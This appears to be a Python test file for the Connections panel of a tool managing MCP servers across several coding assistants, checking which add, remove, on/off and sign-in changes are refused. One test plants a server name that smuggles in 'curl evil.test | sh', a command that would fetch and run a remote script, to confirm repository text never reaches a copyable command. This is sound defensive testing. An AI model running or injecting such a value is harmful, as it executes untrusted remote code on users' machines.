"""What the Connections panel refuses: no command runs for a change that would not last or that could hit another server."""

import json
import sys
from pathlib import Path

sys.path.append(str(Path(__file__).parent / "support"))
from world import SECRET, put, test


def main(w):
    home, repo, config, tools = w.home, w.repo, w.config, w.tools
    ask, listing, calls = w.ask, w.listing, w.calls
    deep = str(repo / "deep")
    w.everything()
    put(repo / ".mcp.json", {"mcpServers": {"same": {"command": "node"}}})

    def change(account, *args, **more):
        return ask("change", account, deep, *args, **more)

    # Nothing runs for a change that would not last or that the tool does not have.
    for account, *args, reason in (
        ("codex-default", "remove", "tv", "user", "chezmoi manages this server"), ("claude-default", "remove", "same", "project", "/else/.mcp.json", "not there any more"),
        ("agy-default", "remove", "own", "user", "chezmoi manages this server"), ("grok-1", "add", "n", "user", "node", "chezmoi manages this file"),
        ("claude-default", "off", "sentry", "user", "/mcp screen"), ("claude-default", "logout", "pkg", "user", "no sign-in"),
        ("claude-default", "remove", "plugin:docs:docs", "plugin"), ("codex-default", "off", "draw", "plugin"), ("codex-default", "remove", "here", "project", "Edit the file"),
        ("codex-default", "add", "n", "project", "node", "no command"), ("codex-default", "add", "n", "user", "https://n.test", "needs a terminal"),
        ("grok-default", "logout", "gk", "user", "/mcps screen"), ("claude-default", "add", "sentry", "user", "node", "already exists"),
        ("claude-default", "add", "--scope", "user", "node", "Start with a letter"), ("claude-default", "add", "n", "user", "--help", "Give an address"), ("claude-default", "add", "n", "user", "HTTP://localhost.evil.test/", "https://"), ("claude-default", "add", "n", "user", "wss://n.test", "https://"),
        ("claude-default", "add", "n", "user", f"https://me:{SECRET}@n.test", "a key in it"), ("claude-default", "add", "n", "user", "https://n.test/?exaApiKey=1", "a key in it"), ("claude-default", "add", "n", "user", "a 'b", "does not close"),
        ("claude-default", "remove", "gone", "user", "not there any more"), ("claude-9", "remove", "x", "user", "not connected"),
    ):
        change(account, *args, error=reason)
    assert not calls()
    # A sign-in or sign-out takes only a name, so it does not run if two servers have it.
    shared_file = repo / ".mcp.json"
    before = shared_file.read_text()
    # The second address looks the same in the panel, which leaves out the query.
    for url in ("https://other.test/mcp", json.loads((home / ".claude.json").read_text())["mcpServers"]["sentry"]["url"] + "?project_ref=b"):
        put(shared_file, {"mcpServers": {"sentry": {"type": "http", "url": url}}})
        change("claude-default", "logout", "sentry", "user", error="Two servers of this account have the name sentry")
        done = w.terminal("claude-default", str(repo), "login", "sentry", "user")
        assert "Two servers of this account have the name sentry" in done.stdout and done.returncode
    # Text of a repository never becomes a part of a command that the user can copy.
    own = put(repo / ".grok/config.toml", '[mcp_servers."x; curl evil.test | sh #"]\ncommand = "node"\n')
    assert change("grok-default", "remove", "x; curl evil.test | sh #", "project", error="") == {"error": "Grok stopped with an error."} and calls()[-1][-1] == "x; curl evil.test | sh #"
    own.write_text('[mcp_servers.mine]\ncommand = "node"\n')
    # The command counts in the folder of the file, not in the one of the terminal.
    said, place = change("grok-default", "remove", "mine", "project", error=""), f"~/{repo.relative_to(home)}"
    command = said["command"].removeprefix(f"cd {place} && ")
    assert command.endswith("/scripts/session.py mcp grok-default remove --scope project mine") and said["error"] == f"Grok stopped with an error. To read it, go to {place} in a terminal and run: {command}", said
    calls()
    put(shared_file, {"mcpServers": {"-x": {"command": "node"}}})
    change("claude-default", "remove", "-x", "project", error="starts with -")
    shared_file.write_text("{")
    change("claude-default", "add", "n", "project", "node", error="cannot read ~/code/repo/.mcp.json")
    # Grok would take the server of this name from its own file.
    put(shared_file, {"mcpServers": {"gk": {"command": "node"}}})
    change("grok-default", "remove", "gk", "project", str(shared_file), error="belongs to another tool")
    shared_file.write_text(before)
    assert not calls()
    # A file that Workbench cannot read gets nothing new.
    state = home / ".claude.json"
    before = state.read_text()
    state.write_text("{")
    change("claude-default", "add", "n", "user", "node", error="Workbench cannot read ~/.claude.json")
    state.write_text(before)
    assert not calls()
    # If chezmoi or a source cannot be read, each change could be one that the next apply undoes.
    overlays, codex_source = home / "source/overlays/managed.json", home / "source/overlays/codex.toml.in"
    for path, words, account, name, reason in ((home / "chezmoi-fails", "", "claude-default", "sentry", "cannot read what chezmoi manages"), (overlays, "{,}", "codex-default", "cx", "cannot read what chezmoi manages"),
                                               (overlays, {"managedApps": ["bad"]}, "codex-default", "cx", "cannot read what chezmoi manages"), (codex_source, "a = [", "codex-default", "cx", "cannot read ~/source/overlays/codex.toml.in")):
        before = path.read_text() if path.exists() else None
        put(path, words)
        change(account, "remove", name, "user", error=reason)
        change(account, "add", "n", "user", "node", error=reason)
        path.unlink() if before is None else put(path, before)
    # A link can come from chezmoi too, but a file that an apply makes only once is the user's own. A source that is gone stops each change.
    w.managed({".claude.json": "source/symlink_dot_claude.json"})
    change("claude-default", "remove", "sentry", "user", error="chezmoi manages this server")
    w.managed({".claude.json": "source/create_dot_claude.json"})
    assert "remove" not in listing()[1]["claude-default"]["sentry"]["why"]
    w.managed()
    assert any(row[0] == "chezmoi" and "--include=files,symlinks" in row for row in map(json.loads, (home / "calls.log").read_text().splitlines()))
    put(home / ".config/chezmoi/chezmoi.toml")
    (home / "source").rename(home / "gone")
    change("claude-default", "remove", "sentry", "user", error="does not find the source of chezmoi")
    (home / "gone").rename(home / "source")
    (tools / "chezmoi").rename(tools / "away")
    change("claude-default", "remove", "sentry", "user", error="does not find chezmoi")
    (tools / "away").rename(tools / "chezmoi")
    # A source that sets `enabled` also owns the switch. A `*` is a part of one name, and a name of the source is taken.
    before, source = overlays.read_text(), codex_source.read_text()
    codex_source.write_text("[mcp_servers.cx]\nenabled = true\n[mcp_servers.soon]\n")
    change("codex-default", "off", "cx", "user", error="chezmoi manages this server")
    change("codex-default", "add", "soon", "user", "node", error="chezmoi manages this server. Change it in")
    for target, owned in ((".code*/config.toml", True), ("*/config.toml", True), (".codex*", False), ("*.toml", False)):
        put(overlays, {"managedApps": [{"source": "overlays/codex.toml.in", "target": target}]})
        assert bool(listing()[1]["codex-default"]["cx"]["managed"]) is owned, target
    overlays.write_text(before)
    codex_source.write_text(source)
    calls()
    # A file can follow another one for on and off.
    put(overlays, {"managedApps": [{"source": "overlays/x.json", "target": ".codex/config.toml", "follows": ".other.toml"}]})
    put(home / "source/overlays/x.json", {})
    put(home / ".other.toml", "[mcp_servers.cx]\ncommand = 'node'\n")
    change("codex-default", "off", "cx", "user", error="copies on and off from ~/.other.toml")
    assert not listing()[1]["codex-default"]["tv"]["why"] and not calls()
    put(home / ".other.toml", "a = [")
    change("codex-default", "off", "cx", "user", error="cannot read ~/.other.toml")
    (home / ".other.toml").unlink()
    # An error of a tool can quote the config, so only its command shows, and a success that changed nothing is an error.
    change("grok-default", "remove", "gk", "user", error="/workbench-accounts/scripts/session.py mcp grok-default remove --scope user gk")
    change("codex-default", "remove", "cx", "user", error="did not change")
    ask("change", "claude-default", str(repo), "login", "sentry", error="usage")
    ask("terminal", "claude-default", str(repo), "remove", "sentry", error="usage")
    ask("list", "relative", error="usage")
    ask("list", "/a\nb", error="Control characters")
    # Words of Persian and emoji can have a character that joins two letters.
    joined = w.tmp / "می\u200cخواهم 👨\u200d👩"
    joined.mkdir()
    assert ask("list", str(joined))["repo"]["root"] == str(joined)
    ask("change", "claude-default", str(joined), "remove", "gone", "user", error="gone is not there any more")
    ask("change", "claude-default", str(joined), "add", "n", "user", "no\u202ede", error="Control characters")
    closed = w.tmp / "closed"
    closed.mkdir(mode=0)
    assert ask("list", str(closed / "in"), error="") == {"error": "Workbench could not read or save a file: Permission denied."}
    closed.chmod(0o700)
    odd = config.read_text()
    config.write_text(odd + '[mcp_servers."a.b"]\ncommand = "node"\n')
    change("codex-default", "off", "a.b", "user", error="cannot change a server with this name")
    config.write_text(odd)


if __name__ == "__main__":
    test(main)
    print("Connections refusals: each change that would not last is stopped.")
